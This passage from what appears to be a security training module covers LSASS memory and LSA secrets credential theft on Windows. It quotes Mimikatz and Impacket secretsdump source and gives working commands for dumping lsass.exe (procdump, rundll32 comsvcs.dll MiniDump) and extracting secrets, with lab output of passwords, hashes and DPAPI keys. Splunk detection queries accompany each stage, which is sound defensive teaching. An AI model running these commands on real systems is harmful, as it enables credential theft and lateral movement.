					kull_m_process_getSid(&sessionData.pSid, cLsass.hLsassMem);

// <SNIP>
```

To extract credentials, Mimikatz uses [kuhl_m_sekurlsa_enum_callback_logondata](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa.c#L380), which invokes the relevant [authentication package callback](https://learn.microsoft.com/en-us/windows/win32/api/ntsecpkg/nc-ntsecpkg-lsa_ap_call_package).

```c
BOOL CALLBACK kuhl_m_sekurlsa_enum_callback_logondata(IN PKIWI_BASIC_SECURITY_LOGON_SESSION_DATA pData, IN OPTIONAL LPVOID pOptionalData)
{
	PKUHL_M_SEKURLSA_GET_LOGON_DATA_CALLBACK_DATA pLsassData = (PKUHL_M_SEKURLSA_GET_LOGON_DATA_CALLBACK_DATA) pOptionalData;
	ULONG i;
	//PDWORD sub = NULL;
	if((pData->LogonType != Network)/* && pData->LogonType != UndefinedLogonType*/)
	{
		//if(IsValidSid(pData->pSid) && GetSidSubAuthorityCount(pData->pSid))
		//	sub = GetSidSubAuthority(pData->pSid, 0);

		//if(!sub || (*sub != 90 && *sub != 96))
		//{
			kuhl_m_sekurlsa_printinfos_logonData(pData);
			for(i = 0; i < pLsassData->nbPackages; i++)
			{
				if(pLsassData->lsassPackages[i]->Module.isPresent && lsassPackages[i]->isValid)
				{
					kprintf(L"\t%s :\t", pLsassData->lsassPackages[i]->Name);
					pLsassData->lsassPackages[i]->CredsForLUIDFunc(pData);
					kprintf(L"\n");
				}
			}
		//}
	}
	return TRUE;
}
```



Afterward, Mimikatz calls [kuhl_m_sekurlsa_msv_enum_cred](https://github.com/gentilkiwi/mimikatz/blob/0c611b1445b22327fcc7defab2c09b63b4f59804/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_msv1_0.c#L95) to extract the MSV authentication package structures associated with the logon session.

```c
VOID kuhl_m_sekurlsa_msv_enum_cred(IN PKUHL_M_SEKURLSA_CONTEXT cLsass, IN PVOID pCredentials, IN PKUHL_M_SEKURLSA_MSV_CRED_CALLBACK credCallback, IN PVOID optionalData)
{
	KIWI_MSV1_0_CREDENTIALS credentials;
	KIWI_MSV1_0_PRIMARY_CREDENTIALS primaryCredentials;
	KULL_M_MEMORY_ADDRESS aLocalMemory = {NULL, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE}, aLsassMemory = {pCredentials, cLsass->hLsassMem};

	while(aLsassMemory.address)
	{
		aLocalMemory.address = &credentials;
		if(kull_m_memory_copy(&aLocalMemory, &aLsassMemory, sizeof(KIWI_MSV1_0_CREDENTIALS)))
		{
			aLsassMemory.address = credentials.PrimaryCredentials;
			while(aLsassMemory.address)
			{
				aLocalMemory.address = &primaryCredentials;
				if(kull_m_memory_copy(&aLocalMemory, &aLsassMemory, sizeof(KIWI_MSV1_0_PRIMARY_CREDENTIALS)))
				{
					aLsassMemory.address = primaryCredentials.Credentials.Buffer;
					if(kull_m_process_getUnicodeString(&primaryCredentials.Credentials, cLsass->hLsassMem))
					{
						if(kull_m_process_getUnicodeString((PUNICODE_STRING) &primaryCredentials.Primary, cLsass->hLsassMem))
						{
							credCallback(cLsass, &primaryCredentials, credentials.AuthenticationPackageId, &aLsassMemory, optionalData);
							LocalFree(primaryCredentials.Primary.Buffer);

							// <SNIP>
```

The actual decryption happens inside the callback [kuhl_m_sekurlsa_msv_enum_cred_callback_pth](https://github.com/gentilkiwi/mimikatz/blob/0c611b1445b22327fcc7defab2c09b63b4f59804/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_msv1_0.c#L37), which calls [LsaUnprotectMemory](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/legacy/ff714510(v=vs.85)). Internally, `LsaUnprotectMemory` relies on [BCryptDecrypt](https://learn.microsoft.com/en-us/windows/win32/api/bcrypt/nf-bcrypt-bcryptdecrypt) to decrypt the credential material.

```c
BOOL CALLBACK kuhl_m_sekurlsa_msv_enum_cred_callback_pth(IN PKUHL_M_SEKURLSA_CONTEXT cLsass, IN PKIWI_MSV1_0_PRIMARY_CREDENTIALS pCredentials, IN DWORD AuthenticationPackageId, IN PKULL_M_MEMORY_ADDRESS origBufferAddress, IN OPTIONAL LPVOID pOptionalData)
{
	PMSV1_0_PTH_DATA_CRED pthDataCred = (PMSV1_0_PTH_DATA_CRED) pOptionalData;
	PBYTE msvCredentials;
	KULL_M_MEMORY_ADDRESS aLocalMemory = {pCredentials->Credentials.Buffer, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE};
	const MSV1_0_PRIMARY_HELPER * helper = kuhl_m_sekurlsa_msv_helper(cLsass);

	if(RtlEqualString(&pCredentials->Primary, &PRIMARY_STRING, FALSE))
	{
		if(msvCredentials = (PBYTE) pCredentials->Credentials.Buffer)
		{
			(*pthDataCred->pSecData->lsassLocalHelper->pLsaUnprotectMemory)(msvCredentials, pCredentials->Credentials.Length);
			*(PBOOLEAN) (msvCredentials + helper->offsetToisLmOwfPassword) = FALSE;
			*(PBOOLEAN) (msvCredentials + helper->offsetToisShaOwPassword) = FALSE;
			if(helper->offsetToisIso)
				*(PBOOLEAN) (msvCredentials + helper->offsetToisIso) = FALSE;
			if(helper->offsetToisDPAPIProtected)
			{
				*(PBOOLEAN) (msvCredentials + helper->offsetToisDPAPIProtected) = FALSE;
				RtlZeroMemory(msvCredentials + helper->offsetToDPAPIProtected, LM_NTLM_HASH_LENGTH);
			}
			RtlZeroMemory(msvCredentials + helper->offsetToLmOwfPassword, LM_NTLM_HASH_LENGTH);
			RtlZeroMemory(msvCredentials + helper->offsetToShaOwPassword, SHA_DIGEST_LENGTH);
			if(pthDataCred->pthData->NtlmHash)
			{
				*(PBOOLEAN) (msvCredentials + helper->offsetToisNtOwfPassword) = TRUE;
				RtlCopyMemory(msvCredentials + helper->offsetToNtOwfPassword, pthDataCred->pthData->NtlmHash, LM_NTLM_HASH_LENGTH);
			}
			else
			{
				*(PBOOLEAN) (msvCredentials + helper->offsetToisNtOwfPassword) = FALSE;
				RtlZeroMemory(msvCredentials + helper->offsetToNtOwfPassword, LM_NTLM_HASH_LENGTH);
			}
			(*pthDataCred->pSecData->lsassLocalHelper->pLsaProtectMemory)(msvCredentials, pCredentials->Credentials.Length);

			kprintf(L"data copy @ %p : ", origBufferAddress->address);
			if(pthDataCred->pthData->isReplaceOk = kull_m_memory_copy(origBufferAddress, &aLocalMemory, pCredentials->Credentials.Length))
				kprintf(L"OK !");
			else PRINT_ERROR_AUTO(L"kull_m_memory_copy");
		}
	}
	else kprintf(L".");
	return TRUE;
}
```

---

## Detect Attacks on the LSA System Service

<u>On the test VM, you can find the compiled sample and the tools at the following locations:</u>

- **splunk.exe**: `C:\Program Files\Splunk\bin\splunk.exe`
- **procdump64.exe**: `C:\Users\Administrator\Desktop\SysinternalsSuite\procdump64.exe`

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">You can start the Splunk daemon with <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>. Its web interface listens on port <code>8000</code>, and inbound and outbound traffic on that port is allowed. From outside the RDP session, open <code>http://10.XX.XX.XX:8000/en-US/app/search/</code> in your browser to access Splunk.</p>
    </div>
</div>

---

LSASS attacks usually follow a sequence of steps (dumping, direct memory access, and sometimes injection). By mapping detections to each stage, we can improve visibility and catch the activity earlier.

#### Process dump activity (`procdump` and `comsvcs.dll`)

A common first step is generating an LSASS dump for offline credential extraction. Process dump activity using Sysinternals [procdump](https://docs.datadoghq.com/security/default_rules/def-000-3o4/) or [comsvcs.dll via rundll32.exe](https://modexp.wordpress.com/2019/08/30/minidumpwritedump-via-com-services-dll/) is commonly used to obtain an offline copy of `lsass.exe` memory, which attackers can later analyze to extract credential material. In practice, `procdump` is a legitimate administrative tool that, when run with sufficient privileges, opens a handle to `lsass.exe` and writes a full process dump. The `comsvcs.dll` technique achieves a similar result by abusing built-in Windows functionality, where `rundll32.exe` loads `comsvcs.dll` and invokes its dump-related export to write the target process memory to disk, often helping adversaries blend in by relying on native components.

The following detection query uses [Sysmon Process Creation (Event ID 1)](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=90001) to flag executions of Sysinternals `procdump`, as well as the built-in dump technique that leverages `rundll32.exe` with `comsvcs.dll`.

```spl
index=main source="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 Image=*procdump*.exe OR (Image=*\\rundll32.exe AND CommandLine="*comsvcs.dll*")
| table _time, ComputerName, User, CommandLine, ParentCommandLine
```

![](images/module-342-032.png)

To validate the detection, you can first trigger it by dumping `lsass.exe` with `procdump64.exe`:

```shell
C:\Users\Administrator\Desktop\SysinternalsSuite>procdump64.exe -accepteula -64 -ma lsass.exe C:\Temp\lsass.dmp

ProcDump v11.0 - Sysinternals process dump utility
Copyright (C) 2009-2022 Mark Russinovich and Andrew Richards
Sysinternals - www.sysinternals.com

[05:17:20] Dump 1 initiated: C:\Temp\lsass.dmp
[05:17:20] Dump 1 writing: Estimated dump file size is 130 MB.
[05:17:20] Dump 1 complete: 130 MB written in 0.9 seconds
[05:17:21] Dump count reached.


C:\Users\Administrator\Desktop\SysinternalsSuite>dir C:\Temp\lsass.dmp
 Volume in drive C has no label.
 Volume Serial Number is 1CE9-1AB3

 Directory of C:\Temp

04/07/2026  05:17 AM       132,705,534 lsass.dmp
               1 File(s)    132,705,534 bytes
               0 Dir(s)  30,901,936,128 bytes free
```

You can also trigger the same detection rule by using the `comsvcs.dll` dumping method via `rundll32.exe`, as shown below.

```shell
C:\> "C:\Windows\System32\rundll32.exe" C:\Windows\System32\comsvcs.dll MiniDump 668 C:\dump2.dmp full

C:\> dir C:\dump2.dmp
 Volume in drive C has no label.
 Volume Serial Number is 1CE9-1AB3

 Directory of C:\Temp

04/07/2026  05:28 AM       132,250,712 dump2.dmp
               1 File(s)    132,250,712 bytes
               0 Dir(s)  30,634,921,984 bytes free
```

Alternatively, you can use the PowerShell variant:

```powershell
PS C:\Users\Administrator> powershell -ExecutionPolicy Bypass -Command "rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump ((Get-Process lsass).Id) C:\temp\dump3 full"
```

The detection rule is triggered in both cases:

![](images/module-342-033.png)


#### Direct access to `lsass.exe` memory ([Sysmon Event ID 10](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=90010))

Even if no dump file is created, attackers can still extract credential material by reading it directly from `lsass.exe`. Sysmon Event ID 10 (`ProcessAccess`) is particularly useful in this scenario because it logs processes that attempt to open handles to `lsass.exe`, along with the access rights that were granted.

```spl
index=main source="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=10 TargetImage=*\\lsass.exe
| table _time, ComputerName, User, SourceImage, SourceProcessId, TargetImage, TargetProcessId, GrantedAccess
```

![](images/module-342-034.png)

A straightforward way to generate this behavior in a lab is by running:

```shell
mimikatz # sekurlsa::logonpasswords
```

You can also use the [procdump64.exe](https://lolbas-project.github.io/lolbas/OtherMSBinaries/Procdump/) method because the process will also open a handle to `lsass.exe`.

#### Remote thread creation into `lsass.exe` (possible injection)

Another pattern to monitor is [code injection](https://attack.mitre.org/techniques/T1055/) into `lsass.exe`. In many injection chains, an attacker first obtains a handle to the target process, then writes a payload into the target address space (for example, via `VirtualAllocEx` and `WriteProcessMemory`), and finally executes that payload by creating a new thread inside the target process. When the target is `lsass.exe`, this technique allows the attacker to run their code under the LSASS security context and interact with sensitive credential material in-memory.

A strong observable signal for this behavior is **remote thread creation** targeting `lsass.exe`, which Sysmon logs as [Event ID 8](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=90008) ([CreateRemoteThread](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createremotethread)). In practice, this event captures the source process that created the thread and key details such as the `StartAddress`, which can help you identify where execution begins inside `lsass.exe`. This detection is useful for surfacing attempts to execute <u>attacker-controlled</u> code within the LSASS process.

```spl
index=main source="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=8 TargetImage=*\\lsass.exe
| table _time, ComputerName, User, SourceImage, SourceProcessId, TargetImage, TargetProcessId, StartAddress
```

![](images/module-342-035.png)

You can test this scenario and the detection query above with Mimikatz. The `/inject` option forces the technique to execute code within the LSASS process, which should generate the corresponding Sysmon Event ID 8 telemetry:

```shell
mimikatz # lsadump::lsa /inject
```


# LSA Secrets
---

During an **interactive logon**, a user provides credential material (for example, a password). `Winlogon.exe` collects this information and passes it to the **Local Security Authority Subsystem Service** (`lsass.exe`), which performs authentication and creates the logon session.

Service account authentication follows a slightly different flow. When a Windows service is configured to run under a specific account, the **Service Control Manager** (SCM) is responsible for authenticating that account when the service starts. Internally, SCM can call [LogonUserExExW](https://learn.microsoft.com/en-us/windows/win32/secauthn/logonuserexexw) and specify a **service logon** type. To support this, Windows stores service account credential material as **LSA secrets** under `HKLM\SECURITY\Policy\Secrets`.

Each service credential is typically stored in a subkey named **`_SC_<ServiceName>`**. The `SECURITY` hive and the `Policy\Secrets` keys are protected and are normally only accessible with **`NT AUTHORITY\SYSTEM`** privileges. The secret values are stored in encrypted form and can be decrypted only with keys derived from system-protected LSA material (tied to the local system’s boot key and LSA secrets).

![](images/module-342-036.png)

In addition to the `_SC_` service secrets, you may also encounter common default LSA secret entries, such as:

* `"$MACHINE.ACC"`: stores the **machine account password** (for example, `DC01$`).
* `DPAPI_SYSTEM`: key material used to protect **machine DPAPI** secrets and related master key operations.
* `NL$KM`: key material used to protect **cached domain logon** data.
* `DefaultPassword`: stores the password used when **AutoLogon** is configured.

Because these values can include service account passwords and other sensitive key material, adversaries who obtain **SYSTEM-level** access often attempt to dump LSA secrets to recover credentials and enable lateral movement.

## Common tools used to dump LSA secrets

* **Impacket `secretsdump.py`**  
  Extracts credential-related data from local or remote systems, including **LSA secrets**, **SAM hashes**, and (when applicable) **cached domain logons**. It supports multiple remote execution and authentication methods (for example, SMB/RPC with NTLM), and it can also operate against offline registry hives.

* **Mimikatz `lsadump::secrets`**  
  Reads and decrypts LSA secrets from the local machine by interacting with Windows security components and protected registry data. This typically requires **high privileges**.


# LSA Secrets Attacks & Detections
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">For this section, you will need the <code>ACADEMY-CATA-CREDACCESS1</code> machine. Scroll to the bottom of the section and click on "<code>Click here to spawn the target system!</code>". Then, RDP into the target IP using the provided credentials. Most of the actions and commands covered from this point through the end of the section can be replicated on the target system, providing a more complete understanding of the topics presented.</p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program and tools at the following paths:</u>

- **secretsdump.py**: `C:\Users\Administrator\Desktop\impacket-master\examples\secretsdump.py`
- **mimikatz.exe**: `C:\Users\Administrator\Desktop\mimikatz_trunk\x64\mimikatz.exe`

---
## Impacket - `secretsdump`

When dumping LSA secrets, Impacket [secretsdump.py](https://github.com/fortra/impacket/blob/255861a51cf0a32cbed16202b7bf92ed26bf5460/examples/secretsdump.py) can work in two ways: it can parse offline registry hives (`SECURITY` and `SYSTEM`), or it can connect to a target host and retrieve the required data remotely over RPC. In the example below, we run it against the local machine via RPC to extract LSA secrets.

```shell
C:\Users\Administrator\Desktop\impacket-master\examples>python secretsdump.py CORP/Administrator:Passw0rd!@127.0.0.1 -debug
Impacket v0.12.0.dev1 - Copyright 2023 Fortra

[+] Impacket Library Installation Path: C:\Users\Administrator\AppData\Local\Programs\Python\Python312\Lib\site-packages\impacket-0.12.0.dev1-py3.12.egg\impacket
[+] Service RemoteRegistry is already running
[+] Retrieving class info for JD
[+] Retrieving class info for Skew1
[+] Retrieving class info for GBG

<SNIP>

[+] Looking into DPAPI_SYSTEM
[*] DPAPI_SYSTEM
dpapi_machinekey:0x9453e533c1a187b6486b364745059b7a94950a16
dpapi_userkey:0xa9d780681ebaf9d98dc22d1e1dec25379fc5c309
[+] Looking into NL$KM
[*] NL$KM
 0000   19 D3 69 2C 1E 06 B2 CC  EF 6D DB DC 89 18 57 40   ..i,.....m....W@
 0010   19 38 78 90 A4 E8 52 8E  F0 05 71 DF 6B DA 34 DB   .8x...R...q.k.4.
 0020   19 A8 A1 36 0D DF 90 FB  BF 53 9E 52 3E 50 5E 0C   ...6.....S.R>P^.
 0030   1D F3 66 42 63 9A F3 11  5F 8A 04 91 46 50 A2 E1   ..fBc..._...FP..
NL$KM:19d3692c1e06b2ccef6ddbdc8918574019387890a4e8528ef00571df6bda34db19a8a1360ddf90fbbf539e523e505e0c1df36642639af3115f8a04914650a2e1
[+] Looking into _SC_Splunkd
[*] _SC_Splunkd
svc-splunk:Splunk@2024!      <--------
```

This output shows several high-value secrets retrieved from the `HKLM\SECURITY` hive. In particular, `_SC_Splunkd` contains a **cleartext service logon password** (`svc-splunk:Splunk@2024!`). The output also includes other LSA secrets, such as `DPAPI_SYSTEM` (machine and user DPAPI master keys) and `NL$KM` (used to protect cached domain credentials).

Under the hood, [secretsdump.py](https://github.com/fortra/impacket/blob/255861a51cf0a32cbed16202b7bf92ed26bf5460/examples/secretsdump.py) dumps LSA secrets by creating an instance of [LSASecrets](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/examples/secretsdump.py#L295) and calling its [dumpSecrets()](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/examples/secretsdump.py#L300) method.

```python
# <SNIP>

    self.__LSASecrets = LSASecrets(SECURITYFileName, bootKey, self.__remoteOps,
                                    isRemote=self.__isRemote, history=self.__history)
    self.__LSASecrets.dumpCachedHashes()
    if self.__outputFileName is not None:
        self.__LSASecrets.exportCached(self.__outputFileName)
    self.__LSASecrets.dumpSecrets()
    if self.__outputFileName is not None:
        self.__LSASecrets.exportSecrets(self.__outputFileName)

# <SNIP>
```

The first step inside [dumpSecrets()](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/impacket/examples/secretsdump.py#L2360) is to enumerate the `HKLM\SECURITY\Policy\Secrets` registry path. During this phase, it also derives the LSA secret key by calling [`self.__getLSASecretKey()`](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/impacket/examples/secretsdump.py#L2379).

```python
def dumpSecrets(self):
    if self.__securityFile is None:
        # No SECURITY file provided
        return

    LOG.info('Dumping LSA Secrets')

    # Let's first see if there are cached entries
    keys = self.enumKey('\\Policy\\Secrets')
    if keys is None:
        # No entries
        return
    try:
        # Remove unnecessary value
        keys.remove(b'NL$Control')
    except:
        pass

    if self.__LSAKey == b'':
        self.__getLSASecretKey()

# <SNIP>
```

To recover the LSA secret key, [`self.__getLSASecretKey()`](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/impacket/examples/secretsdump.py#L2060) reads either `PolEKList` (newer systems) or `PolSecretEncryptionKey` (older fallback). It then passes the encrypted blob to [`self.__decryptLSA()`](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/impacket/examples/secretsdump.py#L2073) to decrypt it and extract the key material.

```python
def __getLSASecretKey(self):
    LOG.debug('Decrypting LSA Key')
    # Let's try the key post XP
    value = self.getValue('\\Policy\\PolEKList\\default')
    if value is None:
        LOG.debug('PolEKList not found, trying PolSecretEncryptionKey')
        # Second chance
        value = self.getValue('\\Policy\\PolSecretEncryptionKey\\default')
        self.__vistaStyle = False
        if value is None:
            # No way :(
            return None

    self.__decryptLSA(value[1])
```

The decryption routine depends on the OS generation. In the “Vista style” path, the code derives a temporary key using `SHA256` and then decrypts using AES. In the older path, it derives a key using `MD5` (iterated 1000 times) and decrypts using RC4. In both cases, the final result is `self.__LSAKey`, which is later used to decrypt the actual secret values.

```py
def __decryptLSA(self, value):
    if self.__vistaStyle is True:
        # ToDo: There could be more than one LSA Keys
        record = LSA_SECRET(value)
        tmpKey = self.__sha256(self.__bootKey, record['EncryptedData'][:32])
        plainText = self.__cryptoCommon.decryptAES(tmpKey, record['EncryptedData'][32:])
        record = LSA_SECRET_BLOB(plainText)
        self.__LSAKey = record['Secret'][52:][:32]

    else:
        md5 = hashlib.new('md5')
        md5.update(self.__bootKey)
        for i in range(1000):
            md5.update(value[60:76])
        tmpKey = md5.digest()
        rc4 = ARC4.new(tmpKey)
        plainText = rc4.decrypt(value[12:60])
        self.__LSAKey = plainText[0x10:0x20]
```

Once [dumpSecrets()](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/impacket/examples/secretsdump.py#L2360) has the LSA secret key, it iterates through each entry under `Policy\Secrets`. For every secret, it attempts to decrypt the current value (`CurrVal`), and if history collection is enabled, it also decrypts the previous value (`OldVal`). Each decrypted secret is then formatted and printed, which is how values like `_SC_*` service secrets end up as cleartext credentials in the output.

```python
for key in keys:
	LOG.debug('Looking into %s' % key)
	valueTypeList = ['CurrVal']
	# Check if old LSA secrets values are also need to be shown
	if self.__history:
		valueTypeList.append('OldVal')

	for valueType in valueTypeList:
		value = self.getValue('\\Policy\\Secrets\\{}\\{}\\default'.format(key,valueType))
		if value is not None and value[1] != 0:
			if self.__vistaStyle is True:
				record = LSA_SECRET(value[1])
				tmpKey = self.__sha256(self.__LSAKey, record['EncryptedData'][:32])
				plainText = self.__cryptoCommon.decryptAES(tmpKey, record['EncryptedData'][32:])
				record = LSA_SECRET_BLOB(plainText)
				secret = record['Secret']
			else:
				secret = self.__decryptSecret(self.__LSAKey, value[1])

			# If this is an OldVal secret, let's append '_history' to be able to distinguish it and
			# also be consistent with NTDS history
			if valueType == 'OldVal':
				key += '_history'
			self.__printSecret(key, secret)

```

---
## Mimikatz `lsadump::secrets` module

To dump LSA secrets with Mimikatz, we run the `lsadump::secrets` command.

```shell
C:\Users\Administrator\Desktop\mimikatz_trunk\x64>whoami
nt authority\system


C:\Users\Administrator\Desktop\mimikatz_trunk\x64>mimikatz.exe

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz # lsadump::secrets
Domain : DC01
SysKey : e1506c987358acb070a8381b09ec0ec4

Local name : DC01 ( S-1-5-21-1024661597-1383920694-2046359202 )
Domain name : CORP ( S-1-5-21-1635562852-2158749973-1976742013 )
Domain FQDN : corp.local

Policy subsystem is : 1.18
LSA Key(s) : 1, default {8fd7cf6a-086d-beea-06e1-a7220c6210fe}
   {8fd7cf6a-086d-beea-06e1-a7220c6210fe} 26f10231135fce94d3fc739a6f81885e4291abd5c1492c3b2bfd5146acfe7ba5

Secret  : $MACHINE.ACC
cur/hex : 74 08 32 f2 be 8a ab ba a1 b4 0a 01 50 d4 37 5f 9c 99 a1 d4 cc 22 03 d6 44 11 98 2d b2 7d 61 07 6e ba 36 ab 02 aa 25 f3 66 80 04 ac 56 df 46 50 c3 36 65 92 cc 99 9d 7d 43 6c 2c fa fc 5e 97 7d 9d 0f 9a e5 c6 4e 6c f8 28 25 cf 0d 51 f5 02 f8 bc f0 bc ba 4e 32 9c d4 29 98 1e 6a 4a fa 25 23 2e 02 76 6d 7e f5 4a a9 f1 10 93 85 09 4a fc 4a a3 f6 65 d3 70 6a e7 ae b6 4d c9 09 06 8f 4c f1 7a ac 5a f1 0e 8d da ec e0 64 8a 01 4a a6 41 e0 c2 b9 1c 6b 8e cf 29 cd 46 e1 72 53 1c b5 58 93 d3 2b 50 3b 31 18 ea 9a 45 b4 bf 54 f7 7c f6 eb 1e ad 90 66 24 99 31 5b 3a 5f f5 f4 06 18 41 f8 c0 8b ae 74 76 96 42 f2 ac 24 ca 0b b6 6e 57 ac 1a a3 98 5b 81 e3 50 d0 7a 4b b5 6e 3e 84 cc 6f 90 07 08 e9 8e 99 cd a7 9e 18 0d 65 20 cd e8 eb
    NTLM:a85981a4ba073ed96cdbffc91e016c5c
    SHA1:e1970c3ae4d705e25153c8f1ed53cd1f95f8ed6d
old/hex : ee b8 82 24 c4 24 c6 38 d6 d5 04 da 70 48 7c 1f db d5 fd 46 42 d7 a4 25 0b 18 49 d2 0c d4 1f b4 b7 d0 0c 3a 38 43 1a b3 8a 26 a0 2e fc 20 39 2c 11 d4 36 fd d0 87 d7 80 5e 8f d0 b3 f7 80 d3 56 dc 43 5c 41 21 e0 01 2c c9 77 8e 0a 56 98 d9 1d 92 65 73 3d f0 ec 85 5b 2d ab ca f9 2f 30 4a 39 2f a1 02 cd d5 7b a4 aa 08 7d 7e 04 f4 3e da 65 a5 7e 27 11 7a 4c 0c 8c 5e 09 35 e1 21 f0 30 36 88 fd 60 cb e6 e7 19 ac 62 69 93 ae 92 4b d9 9f db 41 2d 9e 44 af de 56 c6 40 2e 46 e4 2d d5 6c 98 b0 b6 1d 54 9a bc 25 15 36 80 a6 f2 6e 3e b4 23 4c ce 40 f4 d2 65 72 88 4a bf 12 3a 5e 59 2a fd b9 3d a3 c0 ed 4c 35 40 e4 fe 9c ce cb fb 69 ab 44 f3 64 eb 1f 84 a9 ae 90 f4 3e 4d f1 fd 3c 4f 1c d8 e5 d6 60 0b 87 56 3d d8 96 da d8 e0 56
    NTLM:9d3f49563cb4919544b6e98086a2c5ae
    SHA1:6b02e27afbe4171590cb299514536a11ed04af27

Secret  : DPAPI_SYSTEM
cur/hex : 01 00 00 00 94 53 e5 33 c1 a1 87 b6 48 6b 36 47 45 05 9b 7a 94 95 0a 16 a9 d7 80 68 1e ba f9 d9 8d c2 2d 1e 1d ec 25 37 9f c5 c3 09
    full: 9453e533c1a187b6486b364745059b7a94950a16a9d780681ebaf9d98dc22d1e1dec25379fc5c309
    m/u : 9453e533c1a187b6486b364745059b7a94950a16 / a9d780681ebaf9d98dc22d1e1dec25379fc5c309
old/hex : 01 00 00 00 73 dc ec 49 bf 92 50 9b df b0 95 7c 33 e0 43 b6 53 ad 6e b7 67 cc 49 5e 94 67 d2 0a 68 64 29 af f1 48 7d 39 7e 2e c6 8e
    full: 73dcec49bf92509bdfb0957c33e043b653ad6eb767cc495e9467d20a686429aff1487d397e2ec68e
    m/u : 73dcec49bf92509bdfb0957c33e043b653ad6eb7 / 67cc495e9467d20a686429aff1487d397e2ec68e

Secret  : NL$KM
cur/hex : 19 d3 69 2c 1e 06 b2 cc ef 6d db dc 89 18 57 40 19 38 78 90 a4 e8 52 8e f0 05 71 df 6b da 34 db 19 a8 a1 36 0d df 90 fb bf 53 9e 52 3e 50 5e 0c 1d f3 66 42 63 9a f3 11 5f 8a 04 91 46 50 a2 e1
old/hex : 19 d3 69 2c 1e 06 b2 cc ef 6d db dc 89 18 57 40 19 38 78 90 a4 e8 52 8e f0 05 71 df 6b da 34 db 19 a8 a1 36 0d df 90 fb bf 53 9e 52 3e 50 5e 0c 1d f3 66 42 63 9a f3 11 5f 8a 04 91 46 50 a2 e1

Secret  : _SC_Splunkd / service 'Splunkd' with username : .\svc-splunk
cur/text: Splunk@2024!
old/text: Passw0rd!
```

The LSA secrets module is implemented in [kuhl_m_lsadump_secrets](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/kuhl_m_lsadump.c#L93), which acts as a wrapper around [kuhl_m_lsadump_secretsOrCache](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/kuhl_m_lsadump.c#L95).

```c
NTSTATUS kuhl_m_lsadump_secrets(int argc, wchar_t * argv[])
{
	return kuhl_m_lsadump_secretsOrCache(argc, argv, TRUE);
}
```

In [kuhl_m_lsadump_secretsOrCache](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/kuhl_m_lsadump.c#L103), the LSA secrets logic starts at [line 191](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/kuhl_m_lsadump.c#L191). The function first checks whether a `SYSTEM` hive path was provided via its arguments. If an offline hive is supplied, it opens the `SYSTEM` and `SECURITY` hive files and processes them directly. Otherwise, it opens the live registry and enumerates the required keys.

```c
if(kull_m_string_args_byName(argc, argv, L"system", &szSystem, NULL))
	{
		hDataSystem = CreateFile(szSystem, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
		if(hDataSystem != INVALID_HANDLE_VALUE)
		{
			if(kull_m_registry_open(KULL_M_REGISTRY_TYPE_HIVE, hDataSystem, FALSE, &hSystem))
			{
				if(kuhl_m_lsadump_getComputerAndSyskey(hSystem, NULL, sysKey))
				{
					if(kull_m_string_args_byName(argc, argv, L"security", &szSecurity, NULL))
					{
						hDataSecurity = CreateFile(szSecurity, GENERIC_READ | (cacheData.username ? GENERIC_WRITE : 0), 0, NULL, OPEN_EXISTING, 0, NULL);
						if(hDataSecurity != INVALID_HANDLE_VALUE)
						{
							if(kull_m_registry_open(KULL_M_REGISTRY_TYPE_HIVE, hDataSecurity, cacheData.username ? TRUE : FALSE, &hSecurity))
							{
								kuhl_m_lsadump_getLsaKeyAndSecrets(hSecurity, NULL, hSystem, NULL, sysKey, secretsOrCache, &cacheData);
								kull_m_registry_close(hSecurity);
							}
							CloseHandle(hDataSecurity);
						} else PRINT_ERROR_AUTO(L"CreateFile (SECURITY hive)");
					}
				}
				kull_m_registry_close(hSystem);
			}
			CloseHandle(hDataSystem);
		} else PRINT_ERROR_AUTO(L"CreateFile (SYSTEM hive)");
	}
```

